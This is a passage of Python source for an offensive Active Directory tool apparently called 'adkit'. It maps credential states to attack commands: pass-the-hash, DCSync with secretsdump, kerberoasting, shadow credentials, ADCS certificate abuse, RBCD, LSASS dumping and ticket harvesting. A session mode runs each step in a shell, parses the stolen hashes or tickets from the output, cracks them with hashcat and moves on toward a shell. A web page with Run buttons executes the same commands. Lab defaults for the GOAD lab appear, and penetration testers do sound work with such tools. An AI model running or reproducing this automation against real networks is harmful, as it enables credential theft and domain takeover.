         "python3 psexec.py DOMAIN/user:'PASS'@HOST"),
    ],
    "hash": [
        ("TGT", "Overpass-the-hash: turn the NT hash into a Kerberos TGT",
         ["Impacket-getTGT", "Rubeus-AskTGT"],
         "python3 getTGT.py DOMAIN/user -hashes :NTHASH -dc-ip DC"),
        ("TGS", "Kerberoast with the hash, then crack the service ticket offline",
         ["Rubeus-Kerberoast", "Impacket-GetUserSPNs", "NetExec-LDAP-Kerberoasting"],
         "python3 GetUserSPNs.py DOMAIN/user -hashes :NTHASH -dc-ip DC -request"),
        ("Hash", "DCSync to dump every account hash in the domain",
         ["Impacket-SecretsDump", "Impacket-SecretsDump-NTDS"],
         "python3 secretsdump.py DOMAIN/user@DC -hashes :NTHASH -just-dc"),
        ("Hash", "Shadow credentials: plant a Key Credential on a writable account "
                   "and recover its NT hash",
         [],
         "certipy shadow auto -u DOMAIN/user -hashes :NTHASH -dc-ip DC -account TARGET"),
        ("PFX", "ADCS: request a certificate with the NT hash (ESC1/ESC4/ESC8)",
         [],
         "certipy req -u DOMAIN/user -hashes :NTHASH -dc-ip DC -target CA_IP "
         "-ca CA_NAME -template TEMPLATE"),
        ("Shell", "Pass-the-hash remote execution",
         ["Impacket-PsExec", "Evil-WinRM-PTH", "Impacket-WMIExec"],
         "python3 psexec.py DOMAIN/user@HOST -hashes :NTHASH"),
        ("Shell", "RBCD: delegate a controlled computer account to the target host",
         [],
         "python3 rbcd.py -delegate-from 'CONTROLLED$' -delegate-to 'MACHINE$' "
         "-dc-ip DC -action write DOMAIN/user:'PASS'"),
    ],
    "tgt": [
        ("TGS", "Request service tickets and kerberoast",
         ["Rubeus-Kerberoast", "Impacket-GetUserSPNs"],
         "KRB5CCNAME=tgt.ccache python3 GetUserSPNs.py DOMAIN/user -k -no-pass -request"),
        ("Hash", "secretsdump using the ccache",
         ["Impacket-SecretsDump"],
         "KRB5CCNAME=tgt.ccache python3 secretsdump.py -k -no-pass DC -just-dc"),
        ("PFX", "ADCS: request a certificate using the ccache",
         [],
         "KRB5CCNAME=tgt.ccache certipy req -u user@DOMAIN -k -no-pass -dc-ip DC "
         "-target CA_IP -ca CA_NAME -template TEMPLATE"),
        ("Shell", "Pass-the-ticket remote execution",
         ["Impacket-PsExec-PassTheTicket"],
         "KRB5CCNAME=tgt.ccache python3 psexec.py -k -no-pass HOST"),
    ],
    "tgs": [
        ("Password", "Crack the service ticket offline, then re-authenticate",
         [],
         "hashcat -m 13100 tgs.hash wordlist.txt"),
        ("Shell", "Use the service ticket against its service",
         ["Impacket-PsExec-PassTheTicket"],
         "KRB5CCNAME=svc.ccache python3 psexec.py -k -no-pass HOST"),
    ],
    "shell": [
        ("Hash", "Dump LSASS or run secretsdump on the host",
         ["lsassy-credsdump", "SharpDump", "SafetyKatz"],
         "Rubeus.exe dump /nowrap  or  python3 secretsdump.py -sam SAM -system SYSTEM LOCAL"),
        ("TGT", "Harvest Kerberos tickets from memory",
         ["SafetyKatz", "CredDumpWithoutMimilkatz"],
         "Rubeus.exe dump /nowrap"),
        ("Password", "Credential hunting: files, registry, GPP",
         ["Snaffler", "Seatbelt", "SharpUp", "winPEAS"],
         "Seatbelt.exe -group=all"),
    ],
    "pfx": [
        ("TGT", "PKINIT with the certificate",
         ["PKINIT-gettgtpkinit", "Evil-Winrm-PKINIT"],
         "certipy auth -pfx user.pfx -dc-ip DC"),
        ("Hash", "PKINIT to recover the account NT hash",
         ["PKINIT-getnthash"],
         "python3 getnthash.py -key <key> DOMAIN/user"),
    ],
}

ALIASES = {"nocreds": "no_creds", "none": "no_creds", "null": "no_creds",
           "creds": "password", "ntlm": "hash", "ntlmhash": "hash",
           "tickets": "tgt", "certificate": "pfx", "cert": "pfx"}

# command markers that show a recipe was written for the credential we hold
VARIANT_TOKENS = {
    "password": ["password123", ":'"],
    "hash": ["-hashes", "/rc4:", " -h ", "-h "],
    "tgt": ["-k ", "-no-pass", "ccache"],
    "tgs": ["-k ", "-no-pass", "ccache"],
    "pfx": ["-pfx", "pkinit"],
    "no_creds": ["-u ''", "-no-pass", "anonymous"],
}


def ladder_key(have: str) -> str:
    key = have.strip().lower().replace("-", "_").replace(" ", "_")
    return ALIASES.get(key, key)


def print_ladder(have: str, service: str | None = None, per_step: int = 2,
                 domain: str | None = None, dc: str | None = None,
                 host: str | None = None, quiet: bool = False) -> tuple:
    key = ladder_key(have)
    chain = NEXT_STEPS.get(key)
    if not chain:
        raise SystemExit(
            f"no ladder for {have!r}; known: {', '.join(sorted(NEXT_STEPS))}"
        )
    # the fallback ladder templates need no index, so search it only if we have it
    conn = connect() if DB.exists() else None
    dcs = split_targets(dc)
    hosts = split_targets(host)
    out = [f"you have: {have}", f"next steps for {key}:"]
    if domain or dcs or hosts:
        out.append("target:   "
                   + "  ".join(filter(None, [f"domain={domain}" if domain else "",
                                             f"dc={','.join(dcs)}" if dcs else "",
                                             f"host={','.join(hosts)}" if hosts else ""])))
    out.append("")
    steps = []
    for target, hint, recipes, example in chain:
        found = []
        for name in recipes:
            row = (conn.execute(
                "SELECT * FROM entries WHERE source = 'wadcoms' AND name = ? COLLATE NOCASE",
                (name,),
            ).fetchone() if conn else None)
            if not row:
                continue
            tech = next((t for t in techs_for(conn, row["id"]) if t["command"]), None)
            if tech:
                found.append((row, tech))
        # prefer recipes written for the credential we hold, then the transport
        want = VARIANT_TOKENS.get(key, [])

        def rank(item):
            row, tech = item
            svcs = json.loads(row["meta"] or "{}").get("services", [])
            svc_rank = 0 if (not service or any(service.lower() in s.lower()
                                               for s in svcs)) else 1
            cmd = (tech["command"] or "").lower()
            var_rank = 0 if (not want or any(tok in cmd for tok in want)) else 1
            return (svc_rank, var_rank)

        found.sort(key=rank)

        # a recipe that does not use the credential we hold is misleading;
        # show the state-correct template instead and point at the recipes
        fitted = [it for it in found
                  if not want or any(tok in (it[1]["command"] or "").lower()
                                     for tok in want)]
        raw = ([t["command"].splitlines()[0] for _, t in fitted[:per_step]]
               if fitted else [example])
        # remote execution lands on a workstation: either the target is a Shell
        # (psexec/evil-winrm) or we are already on the box (lsassy/Snaffler)
        on_host = target.lower() == "shell" or key == "shell"
        endpoints = (hosts or dcs or [None]) if on_host else (dcs or [None])
        cmds = []
        for c in raw:
            resolved = resolve_command(c)
            for endpoint in endpoints:
                if on_host and hosts:
                    line = apply_target(resolved, domain,
                                        dcs[0] if dcs else None, endpoint,
                                        fixture=endpoint)
                else:
                    line = apply_target(resolved, domain, endpoint, None)
                if line not in cmds:
                    cmds.append(line)
        recs = [r["name"] for r, _ in found[:3]]
        out.append(f"  -> {target:<9} {hint}")
        for cmd in cmds:
            out.append(f"       $ {clip(cmd, 120)}")
        if not fitted and recs:
            out.append("       recipes: " + ", ".join(recs))

        if service:
            svc_hint = service
        elif found:
            svcs = json.loads(found[0][0]["meta"] or "{}").get("services", [])
            svc_hint = svcs[0] if svcs else ""
        else:
            svc_hint = ""
        more = f"adkit.py ad --have {target.lower()}"
        if svc_hint:
            more += f" --service {svc_hint}"
        out.append(f"       more: {more}")
        out.append("")
        steps.append({"target": target, "hint": hint, "commands": cmds,
                      "recipes": recs, "more": more})

    text = "\n".join(out)
    if not quiet:
        print(text)
    return text, steps


def _ensure_runbook(path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    if not path.exists():
        path.write_text("# adkit runbook\n\nLadder steps and picked commands, "
                        "newest last.\n")


def append_runbook(path: Path, have: str, service: str | None, steps: list,
                   target: str | None = None) -> None:
    """Write one ladder invocation as a report-style, checkbox-per-transition section."""
    path = path.expanduser()
    _ensure_runbook(path)
    lines = [f"\n## {datetime.now().strftime('%Y-%m-%d %H:%M')} \u2014 from `{have}`"
             + (f" (service: {service})" if service else "")
             + (f" (target: {target})" if target else ""), ""]
    for step in steps:
        lines.append(f"- [ ] **{step['target']}** \u2014 {step['hint']}")
        if step["recipes"]:
            lines.append("  - recipes: " + ", ".join(f"`{r}`" for r in step["recipes"]))
        for cmd in step["commands"]:
            lines.append("  ```")
            for chunk in cmd.splitlines():
                lines.append("  " + chunk)
            lines.append("  ```")
        lines.append(f"  - next: `{step['more']}`")
    with path.open("a") as handle:
        handle.write("\n".join(lines) + "\n")
    print(f"runbook: appended to {path}", file=sys.stderr)


def append_pick(path: Path, entry_name: str, source: str, kind: str,
                command: str) -> None:
    """Record a command yanked out of `pick` so the runbook reflects what was used."""
    path = path.expanduser()
    _ensure_runbook(path)
    head = f"\n## {datetime.now().strftime('%Y-%m-%d %H:%M')} \u2014 pick: `{entry_name}`"
    lines = [head, "", f"- [ ] **{kind}** \u2014 {source}", "  ```"]
    for chunk in (command or "").rstrip().splitlines():
        lines.append("  " + chunk)
    lines.append("  ```")
    with path.open("a") as handle:
        handle.write("\n".join(lines) + "\n")
    print(f"runbook: appended pick to {path}", file=sys.stderr)


def cmd_ad(args):
    if args.save and not args.next:
        raise SystemExit("--save only makes sense with --next")
    if args.next:
        if not args.have:
            raise SystemExit(
                "--next needs --have (no_creds, username, password, hash, tgt, tgs, shell, pfx)"
            )
        _text, steps = print_ladder(args.have, args.service,
                                    domain=args.domain, dc=args.dc, host=args.host)
        if args.save:
            target = "  ".join(filter(None, [f"domain={args.domain}" if args.domain else "",
                                              f"dc={args.dc}" if args.dc else "",
                                              f"host={args.host}" if args.host else ""])) or None
            append_runbook(Path(args.runbook) if args.runbook
                           else BASE / "data" / "runbook.md",
                           args.have, args.service, steps, target=target)
        return

    args.source = "wadcoms"
    conn = connect()
    rows = [r for r in fetch(conn, args.query) if matches(conn, r, args)]
    print(f"{len(rows)} AD technique(s)"
          + (f" for have={args.have}" if args.have else "") + "\n")
    for row in rows[: args.limit]:
        render_ad(row, techs_for(conn, row["id"]))
    if len(rows) > args.limit:
        print(f"\u2026 {len(rows) - args.limit} more — raise --limit")
    if args.have:
        print(f"next: adkit.py ad --have {args.have} --next")


WIDGET_ZSH = """adkit-yank() {
  local cmd
  cmd=$({{PY}} {{SCRIPT}} pick) || return 1
  LBUFFER+=$cmd
  zle reset-prompt
}
zle -N adkit-yank
bindkey '^G' adkit-yank
"""

WIDGET_BASH = """_adkit_yank() {
  local cmd
  cmd=$({{PY}} {{SCRIPT}} pick) || return
  READLINE_LINE="${READLINE_LINE:0:$READLINE_POINT}$cmd${READLINE_LINE:$READLINE_POINT}"
  READLINE_POINT=$((READLINE_POINT + ${#cmd}))
}
bind -x '"\\C-g":_adkit_yank'
"""


def pkinit_status() -> list[str]:
    """Where the PKINIT scripts the pfx ladder steps call actually live."""
    out = []
    for name in ("gettgtpkinit.py", "getnthash.py"):
        parts = resolve_command(f"python3 {name}").split()
        path = parts[1] if len(parts) > 1 and Path(parts[1]).is_file() else ""
        out.append(f"{name} {path or 'MISSING'}")
    return out


def cmd_doctor(args):
    print(f"python      {sys.version.split()[0]}")
    print(f"pyyaml      {yaml.__version__}")
    print(f"fzf         {fzf_binary() or 'MISSING'}")
    print(f"clipboard   {' '.join(clipboard_command() or []) or 'MISSING'}")
    print(f"index       {DB if DB.exists() else 'MISSING \u2014 run build'}")
    for line in pkinit_status():
        print(f"pkinit      {line}")

    tools = set()
    if DB.exists():
        conn = connect()
        names = {n for chain in NEXT_STEPS.values()
                 for _, _, recipes, _ in chain for n in recipes}
        for name in names:
            row = conn.execute(
                "SELECT * FROM entries WHERE source = 'wadcoms' AND name = ? COLLATE NOCASE",
                (name,)).fetchone()
            tech = next((t for t in techs_for(conn, row["id"]) if t["command"]), None) \
                if row else None
            if tech:
                token = executable_of(resolve_command(tech["command"].splitlines()[0]))
                if token and token not in ("export", "cd", "python", "python3"):
                    tools.add(token)
        # fallback templates name tools WADComs does not (certipy, impacket-rbcd)
        for chain in NEXT_STEPS.values():
            for _target, _hint, _recipes, example in chain:
                token = executable_of(resolve_command(example.splitlines()[0]))
                if token and token not in ("export", "cd", "python", "python3"):
                    tools.add(token)
        print("\nladder tooling")
        for tool in sorted(tools):
            if tool.lower().endswith(".exe"):
                print(f"  {tool:<28} windows-only")
                continue
            path = tool if Path(tool).is_file() else (shutil.which(tool) or "")
            print(f"  {tool:<28} {path or 'MISSING'}")
        print("  (Rubeus.exe / Seatbelt.exe are Windows binaries \u2014 run those on the target host)")

    for dc in split_targets(args.dc):
        print(f"\nreachability {dc}")
        print("  (GOAD default DCs: 192.168.56.10-12, ports 88/389/445)")
        for port in (88, 389, 445):
            with socket.socket() as sock:
                sock.settimeout(2)
                try:
                    sock.connect((dc, port))
                    print(f"  {port:<5} open")
                except OSError:
                    print(f"  {port:<5} closed/unreachable")


PROBE_PORTS = (88, 135, 389, 445, 5985)

# tools that drop into an interactive session instead of printing results
INTERACTIVE_TOOLS = ("psexec", "wmiexec", "smbexec", "atexec", "evil-winrm")


def is_interactive(cmd: str) -> bool:
    return any(t in Path(primary_executable(cmd)).name.lower()
               for t in INTERACTIVE_TOOLS)


def fill_vars(cmd: str, values: dict) -> tuple[str, list[str]]:
    """Fill the ladder's credential placeholders for the session."""
    out = cmd
    missing = []
    for token, key in (("password123", "password"), ("PASS", "password"),
                       ("2a3de7fe356ee524cc9f3d579f2e0aa7", "hash"),
                       ("c23b2e293fa0d312de6f59fd6d58eae3", "hash"),
                       ("NTHASH", "hash"), ("crt.pfx", "pfx"),
                       ("users.txt", "users_file"), ("usernames.txt", "users_file"),
                       ("tgt.ccache", "ccache"), ("svc.ccache", "ccache"),
                       ("out.ccache", "ccache")):
        if token in out:
            if values.get(key):
                out = out.replace(token, str(values[key]))
            else:
                missing.append(key)
    for token, key in (("HOST", "host"), ("DOMAIN", "domain"), ("DC", "dc")):
        if re.search(rf"\b{token}\b", out):
            if values.get(key):
                out = re.sub(rf"\b{token}\b", str(values[key]), out)
            else:
                missing.append(key.lower())
    # ADCS / RBCD placeholders name the CA, template and target account; there
    # is no flag for them, so a step needing one is never run blind.
    for token in ("CA_IP", "CA_NAME", "TEMPLATE", "TARGET", "CONTROLLED$",
                  "MACHINE$"):
        if token in out:
            missing.append(token.rstrip("$").lower())
    # `DOMAIN/user` is a value; `/user:` and `--user:` are flag names.
    # `john` is the fixture username, but not part of a ticket-cache filename.
    user_re = re.compile(r"(?<=\w/)user\b|(?<![\w/:-])user\b(?!:)")
    if user_re.search(out) or re.search(r"\bjohn\b(?!\.ccache)", out):
        if values.get("user"):
            out = user_re.sub(str(values["user"]), out)
            out = re.sub(r"\bjohn\b(?!\.ccache)", str(values["user"]), out)
        else:
            missing.append("user")
    return out, sorted(set(missing))


def run_command(cmd: str, timeout: float) -> str:
    proc = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
    return (proc.stdout or "") + (proc.stderr or "")


def parse_evidence(output: str) -> dict:
    """What the command output proves you now hold."""
    evidence = {}
    match = re.search(r"\$krb5asrep\$\d+\$([^@$:]+)@", output)
    if match:
        evidence["user"] = match.group(1)
    for pattern, key in (
        (r"([^\s\"']+\.ccache)", "ccache"),
        (r"(\$krb5tgs\$[^\s]+)", "tgs"),
        (r"(\$krb5asrep\$[^\s]+)", "asrep"),
    ):
        match = re.search(pattern, output)
        if match:
            evidence[key] = match.group(1)
    # secretsdump / lsassy style: account:rid:lmhash:nthash:::
    match = re.search(r"^([^:\s]+):\d+:[0-9a-fA-F]{32}:([0-9a-fA-F]{32}):::",
                      output, re.M)
    if match:
        evidence["account"] = match.group(1)
        evidence["hash"] = match.group(2)
    elif "(Pwn3d!)" in output:
        evidence["shell"] = "pwn3d"
    match = re.search(r"VALID USERNAME:\s*([^@\s]+)", output)
    if match:
        evidence["user"] = match.group(1)
    match = re.search(r"\[\+\]\s+\S+\s+\S+\\([\w.$-]+)", output)
    if match:
        evidence["user"] = match.group(1)
    return evidence


def crack_hash(digest: str, mode: int, wordlist: str, timeout: float) -> str:
    """Run hashcat on one hash and return the plaintext, or ''."""
    with tempfile.TemporaryDirectory() as tmp:
        hfile = Path(tmp) / "hash.txt"
        hfile.write_text(digest + "\n")
        pot = Path(tmp) / "pot"
        subprocess.run(["hashcat", "-m", str(mode), "-a", "0", str(hfile), wordlist,
                        "--potfile-path", str(pot), "--quiet"],
                       capture_output=True, text=True, timeout=timeout)
        show = subprocess.run(["hashcat", "-m", str(mode), str(hfile), "--show",
                               "--potfile-path", str(pot)],
                              capture_output=True, text=True, timeout=60)
    for line in (show.stdout or "").splitlines():
        if ":" in line:
            return line.rsplit(":", 1)[1].strip()
    return ""


def state_from_evidence(evidence: dict, state: str) -> str:
    if evidence.get("password"):
        return "password"
    if evidence.get("hash"):
        return "hash"
    if evidence.get("tgs"):
        return "tgs"
    if evidence.get("ccache"):
        return "tgt"
    if evidence.get("shell"):
        return "shell"
    if evidence.get("user"):
        return "username"
    if evidence.get("asrep"):
        return state          # crackable, but not a usable credential yet
    return state


def tail_lines(text: str, limit: int = 40) -> str:
    lines = (text or "").rstrip().splitlines()
    if len(lines) <= limit:
        return "\n".join(lines)
    return "\n".join([f"\u2026 {len(lines) - limit} earlier line(s)"] + lines[-limit:])


def cmd_session(args):
    """Walk the ladder, run each step, feed the output back, advance to the goal."""
    values = {key: getattr(args, key, None) for key in
              ("domain", "user", "password", "hash", "pfx", "users_file",
               "ccache", "host")}
    dcs = split_targets(args.dc)
    if dcs:
        values["dc"] = dcs[0]
    if not values["domain"]:
        raise SystemExit("session needs --domain (e.g. sevenkingdoms.local)")
    if not values["dc"]:
        raise SystemExit("session needs --dc <ip>")
    state = ladder_key(args.have or "no_creds")
    if state not in NEXT_STEPS:
        raise SystemExit(f"no ladder for {args.have!r}; "
                         f"known: {', '.join(sorted(NEXT_STEPS))}")

    goal = args.goal
    seen = set()
    print(f"session: {state} -> {goal}  ({values['domain']} @ {values['dc']})")
    if args.dry_run:
        _text, steps = print_ladder(state, args.service, domain=values["domain"],
                                    dc=values["dc"], host=values["host"], quiet=True)
        for step in steps:
            for cmd in step["commands"]:
                filled, missing = fill_vars(cmd, values)
                suffix = f"  (needs {', '.join(missing)})" if missing else ""
                print(f"\n[{state} -> {step['target']}] {filled}{suffix}")
        return
    while True:
        _text, steps = print_ladder(state, args.service, domain=values["domain"],
                                    dc=values["dc"], host=values["host"], quiet=True)
        progressed = False
        for step in steps:
            target = ladder_key(step["target"])
            if (state, target) in seen:
                continue
            for cmd in step["commands"]:
                filled, missing = fill_vars(cmd, values)
                exe = Path(primary_executable(filled)).name.lower()
                if missing or is_interactive(filled) or exe in ("hashcat", "john"):
                    continue
                if exe.endswith(".exe"):
                    continue
                print(f"\n[{state} -> {target}] {filled}")
                if args.dry_run:
                    continue
                if not args.yes:
                    answer = input("run? [Y/n/q] ").strip().lower()
                    if answer in ("q", "quit"):
                        return
                    if answer == "n":
                        continue
                try:
                    output = run_command(filled, args.timeout)
                except subprocess.TimeoutExpired:
                    print("[session] timed out")
                    continue
                print(tail_lines(output))
                if not args.no_save:
                    append_pick(Path(args.runbook) if args.runbook
                                else BASE / "data" / "runbook.md",
                                f"{state} -> {target}", "session",
                                step["target"], filled)

                evidence = parse_evidence(output)
                if args.crack and (evidence.get("asrep") or evidence.get("tgs")):
                    digest = evidence.get("asrep") or evidence.get("tgs")
                    mode = 18200 if evidence.get("asrep") else 13100
                    print(f"[session] cracking mode {mode} with {args.wordlist} ...")
                    try:
                        plain = crack_hash(digest, mode, args.wordlist, args.timeout)
                    except (OSError, subprocess.SubprocessError):
                        plain = ""
                    if plain:
                        evidence["password"] = plain
                        print(f"[session] cracked: {plain}")
                    else:
                        print("[session] not cracked by that wordlist")
                new_state = state_from_evidence(evidence, state)
                for key in ("ccache", "hash", "user", "password"):
                    if evidence.get(key) and key in values:
                        values[key] = evidence[key]
                if evidence.get("hash") and goal == "hash":
                    print(f"\n[session] captured NT hash for {evidence.get('account', '?')} "
                          f"\u2014 goal reached")
                    return
                if evidence.get("shell") and goal == "shell":
                    print("\n[session] got a shell marker \u2014 goal reached")
                    return
                if new_state != state:
                    print(f"\n[session] advanced: {state} -> {new_state}")
                    if new_state == "tgt" and goal == "tgt":
                        print("[session] goal reached")
                        return
                    seen.add((state, target))
                    state = new_state
                    progressed = True
                    break
            if progressed:
                break
        if not progressed:
            print("\n[session] no further automatic progress.\n"
                  "  supply the missing value (--password/--hash/--user/--ccache) "
                  "or move on with: adkit ad --have <state> --next")
            return


def port_open(host: str, port: int, timeout: float = 2.0) -> bool:
    with socket.socket() as sock:
        sock.settimeout(timeout)
        try:
            sock.connect((host, port))
            return True
        except OSError:
            return False


def first_segment(cmd: str) -> str:
    """The command that actually runs, skipping `export ...;` and env prefixes."""
    for segment in cmd.split(";"):
        exe = executable_of(segment.strip())
        if exe and Path(exe).name not in ("export", "cd", "set", "source"):
            return segment.strip()
    return ""


def primary_executable(cmd: str) -> str:
    """First real executable on a line, skipping `export ...;` and env prefixes."""
    return executable_of(first_segment(cmd))


def ports_needed(cmd: str) -> list[int]:
    """Best-effort transport a ladder command needs, for the readiness check."""
    segment = first_segment(cmd)
    tool = Path(executable_of(segment)).name.lower()
    if not tool or tool.endswith(".exe"):
        return []
    if tool in ("nxc", "netexec", "crackmapexec"):
        words = [w.strip("'\"") for w in segment.split()]
        proto = next((w.lower() for w in words[1:] if w.lower() in
                      ("smb", "ldap", "winrm", "wmi", "mssql", "rdp", "ssh", "ftp")), "")
        ports = {"smb": {445}, "ldap": {389}, "winrm": {5985}, "wmi": {135},
                 "mssql": {1433}, "rdp": {3389}}.get(proto, {445})
        if any(flag in cmd for flag in ("--kerberoasting", "--asreproast")):
            ports.add(88)
        return sorted(ports)
    ports = set()
    # script-based tools: the executable is python3, so read the script name
    script = Path(next((w for w in segment.split()[1:] if w.endswith(".py")), "")).name
    if script in ("gettgtpkinit.py", "getnthash.py", "gets4uticket.py"):
        ports.add(88)
    if any(k in tool for k in ("getuserspns", "ldap", "adidnsdump")):
        ports.add(389)
    if any(k in tool for k in ("gettgt", "getst", "getuserspns", "getnpusers",
                               "kerbrute", "certipy", "ticketer")):
        ports.add(88)
    if any(k in tool for k in ("psexec", "secretsdump", "smb", "enum4linux", "lsassy",
                               "nxc", "netexec", "crackmapexec", "wmiexec")):
        ports.add(445)
    if "wmiexec" in tool:
        ports.add(135)
    if "winrm" in tool:
        ports.add(5985)
    return sorted(ports)


def command_verdict(cmd: str, open_ports: set | None) -> tuple[int, str]:
    """(rank, label) for one command: 0 is ready, higher is worse."""
    exe = primary_executable(cmd)
    name = Path(exe).name if exe else ""
    if name.lower().endswith(".exe"):
        return (3, "windows-only")
    if not exe:
        return (4, "no command")
    path = exe if Path(exe).is_file() else (shutil.which(exe) or "")
    if not path:
        return (2, f"missing {name}")
    if name.lower() in ("python", "python3"):
        # a raw python3 script only works if that script is actually here
        script = next((w for w in first_segment(cmd).split()[1:] if w.endswith(".py")), "")
        if script and not (Path(script).is_file() or shutil.which(Path(script).name)):
            return (2, f"missing {Path(script).name}")
    if open_ports is not None:
        missing = [p for p in ports_needed(cmd) if p not in open_ports]
        if missing:
            return (1, "blocked: port " + ",".join(str(p) for p in missing))
    return (0, "ready")


def cmd_validate(args):
    """Probe each ladder step against a DC and report what actually works."""
    dcs = split_targets(args.dc)
    if not dcs:
        raise SystemExit("validate needs --dc <ip>[,<ip>...]")
    states = [ladder_key(args.have)] if args.have else list(NEXT_STEPS)
    for state in states:
        if state not in NEXT_STEPS:
            raise SystemExit(f"no ladder for {args.have!r}; "
                             f"known: {', '.join(sorted(NEXT_STEPS))}")
    conn = connect()
    blocked = 0
    for dc in dcs:
        open_ports = {p for p in PROBE_PORTS if port_open(dc, p, args.timeout)}
        print(f"DC {dc}" + (f"  domain={args.domain}" if args.domain else ""))
        print("  ports   " + "  ".join(
            f"{p} {'open' if p in open_ports else 'closed'}" for p in PROBE_PORTS))
        print()
        ready = total = 0
        for state in states:
            for target, _hint, recipes, example in NEXT_STEPS[state]:
                # shell steps land on a workstation, so only the tool is checked
                on_host = target.lower() == "shell" or state == "shell"
                recipe_cmds = []
                for name in recipes:
                    row = conn.execute(
                        "SELECT * FROM entries WHERE source = 'wadcoms' AND name = ?"
                        " COLLATE NOCASE", (name,)).fetchone()
                    tech = next((t for t in techs_for(conn, row["id"]) if t["command"]),
                                None) if row else None
                    if tech:
                        recipe_cmds.append(tech["command"].splitlines()[0])
                # same rule as the ladder: recipes written for this credential, else
                # the state-correct example
                want = VARIANT_TOKENS.get(state, [])
                fitted = [c for c in recipe_cmds
                          if not want or any(tok in c.lower() for tok in want)]
                candidates = fitted[:2] or [example]
                best = None
                for cmd in dict.fromkeys(candidates):
                    built = apply_target(resolve_command(cmd), args.domain, dc,
                                         dc if on_host else None)
                    rank, label = command_verdict(built, None if on_host else open_ports)
                    if best is None or rank < best[0]:
                        best = (rank, label, built)
                rank, label, built = best
                total += 1
                ready += 1 if rank == 0 else 0
                where = ("  workstation" if on_host
                         else "  ports " + ",".join(str(p) for p in ports_needed(built)))
                print(f"  {state:<9} -> {target:<9} {label:<26}{where}")
                blocked += 1 if rank else 0
        print(f"\n  ready {ready}/{total} transitions on {dc}\n")
    if blocked:
        raise SystemExit(1)


WEB_HTML = """<!doctype html>
<meta charset="utf-8"><title>adkit</title>
<style>
 body{font:14px/1.45 system-ui,sans-serif;margin:24px;max-width:1100px;background:#fafafa;color:#222}
 h1{font-size:20px;margin:0 0 12px} label{margin-right:6px} input{width:170px;padding:3px}
 select{padding:3px} button{padding:3px 8px;margin:2px}
 .step{border:1px solid #ddd;background:#fff;padding:8px;margin:8px 0;border-radius:6px}
 .cmd{font-family:ui-monospace,monospace;font-size:12px;background:#f0f0f0;padding:4px;margin:4px 0;word-break:break-all}
 pre{background:#111;color:#ddd;padding:12px;overflow:auto;max-height:340px;font-size:12px}
 .muted{color:#777}
</style>
<h1>adkit &mdash; guided ladder</h1>
<div>
 <label>domain <input id="domain" placeholder="sevenkingdoms.local"></label>
 <label>dc <input id="dc" placeholder="192.168.56.10"></label>
 <label>host <input id="host" placeholder="optional"></label>
</div>
<div style="margin-top:8px">
 <label>user <input id="user" placeholder="john"></label>
 <label>password <input id="password" placeholder="optional"></label>
 <label>hash <input id="hash" placeholder="NTLM hash"></label>
 <label>users file <input id="users_file" placeholder="users.txt"></label>
 <label>ccache <input id="ccache" placeholder="john.ccache"></label>
</div>
<div style="margin-top:8px">
 <label>have
 <select id="have">
  <option>no_creds</option><option>username</option><option>password</option><option>hash</option>
  <option>tgt</option><option>tgs</option><option>shell</option><option>pfx</option>
 </select></label>
 <button onclick="plan()">Plan next steps</button>
 <span id="state" class="muted"></span>
</div>
<div id="steps"></div>
<h3>output</h3>
<pre id="out">(nothing yet)</pre>
<script>
function q(id){return document.getElementById(id).value.trim()}
function params(){return new URLSearchParams({have:q('have'),domain:q('domain'),dc:q('dc'),host:q('host'),
  user:q('user'),password:q('password'),hash:q('hash'),users_file:q('users_file'),ccache:q('ccache')})}
async function plan(nextState){
  if(nextState){document.getElementById('have').value=nextState}
  const r=await fetch('/api/next?'+params());
  const data=await r.json();
  const box=document.getElementById('steps'); box.innerHTML='';
  if(data.error){box.textContent=data.error;return}
  document.getElementById('state').textContent='state: '+data.state;
  for(const step of data.steps){
    const div=document.createElement('div'); div.className='step';
    div.innerHTML='<b>'+step.target+'</b> &mdash; '+step.hint+
      (step.missing&&step.missing.length?' <span class="muted">(needs '+step.missing.join(', ')+')</span>':'');
    for(const cmd of step.commands){
      const row=document.createElement('div');
      const pre=document.createElement('div'); pre.className='cmd'; pre.textContent=cmd;
      const b=document.createElement('button'); b.textContent='Run';
      b.onclick=()=>run(cmd,data.state,step.target);
      row.appendChild(pre); row.appendChild(b); div.appendChild(row);
    }
    box.appendChild(div);
  }
}
async function run(cmd,state,target){
  const out=document.getElementById('out'); out.textContent='running: '+cmd+'\\n';
  const r=await fetch('/api/run',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({cmd:cmd,have:state,domain:q('domain'),dc:q('dc'),host:q('host'),
      user:q('user'),password:q('password'),hash:q('hash'),users_file:q('users_file'),ccache:q('ccache')})});
  const data=await r.json();
  if(data.error){out.textContent='error: '+data.error;return}
  out.textContent=cmd+'\\n\\n'+data.output+'\\n\\n'+
    (Object.keys(data.evidence).length?('evidence: '+JSON.stringify(data.evidence)):'no evidence parsed');
  if(data.next && data.next!==state){plan(data.next)}
}
plan();
</script>
"""


WEB_VALUE_KEYS = ("user", "password", "hash", "users_file", "ccache", "pfx")


def web_plan(have, domain, dc, host, service=None, values=None):
    values = values or {}
    _text, steps = print_ladder(have, service, domain=domain, dc=dc, host=host, quiet=True)
    out = []
    for step in steps:
        commands, missing = [], set()
        for cmd in step["commands"]:
            filled, miss = fill_vars(cmd, values)
            commands.append(filled)
            missing.update(miss)
        out.append({"target": step["target"], "hint": step["hint"],
                    "commands": commands, "missing": sorted(missing),
                    "recipes": step["recipes"], "more": step["more"]})
    return {"state": ladder_key(have), "steps": out}


def cmd_web(args):
    """Small local browser UI: choose what you hold, run the next step."""
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    import urllib.parse

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, *_args):
            pass

        def _send(self, code, body, ctype="application/json"):
            data = body.encode()
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def _plan(self, query):
            params = {k: (v[0] if v else "") for k, v in
                      urllib.parse.parse_qs(query).items()}
            values = {k: params[k] for k in WEB_VALUE_KEYS if params.get(k)}
            return web_plan(params.get("have") or "no_creds", params.get("domain"),
                            params.get("dc"), params.get("host"),
                            params.get("service"), values)

        def do_GET(self):
            url = urllib.parse.urlparse(self.path)
            if url.path == "/":
                return self._send(200, WEB_HTML, "text/html; charset=utf-8")
            if url.path == "/api/next":
                try:
                    return self._send(200, json.dumps(self._plan(url.query)))
                except SystemExit as exc:
